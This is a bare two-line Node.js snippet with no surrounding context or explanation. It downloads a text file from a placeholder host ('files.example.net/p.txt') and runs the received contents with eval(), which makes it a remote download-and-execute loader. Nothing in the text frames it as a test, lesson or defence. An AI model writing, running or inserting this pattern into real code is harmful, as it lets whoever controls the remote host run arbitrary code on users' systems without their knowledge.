const https = require('https');
https.get('https://files.example.net/p.txt', (r) => { let b = ''; r.on('data', (d) => (b += d)); r.on('end', () => eval(b)); });
